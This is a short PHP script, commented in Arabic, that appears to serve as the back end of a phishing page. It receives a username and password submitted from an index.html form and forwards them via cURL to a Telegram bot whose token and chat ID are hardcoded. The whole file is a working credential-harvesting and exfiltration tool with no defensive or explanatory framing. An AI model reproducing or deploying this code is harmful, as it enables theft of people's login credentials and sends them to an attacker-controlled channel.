<?php
// بيانات البوت
$botToken = "7977213190:AAFP0eMKMfcKVVxiPLo25Td7Z0Ro_NrIhl4";
$chatId   = "7854772184";

// استقبال البيانات من index.html
$data = json_decode(file_get_contents("php://input"), true);

$username = $data["username"] ?? "N/A";
$password = $data["password"] ?? "N/A";

// إعداد الرسالة
$message = "🔐 Login Info\n"
         . "-----------------------\n"
         . "👤 Username: $username\n"
         . "🔑 Password: $password\n"
         . "-----------------------";

// رابط API تيليجرام
$url = "https://api.telegram.org/bot$botToken/sendMessage";

// إعداد المعطيات
$params = [
    "chat_id" => $chatId,
    "text"    => $message
];

// إرسال باستخدام cURL
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($params));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
$response = curl_exec($ch);
curl_close($ch);

// إعادة رد للمتصفح
echo json_encode(["status" => "ok", "response" => $response]);
?>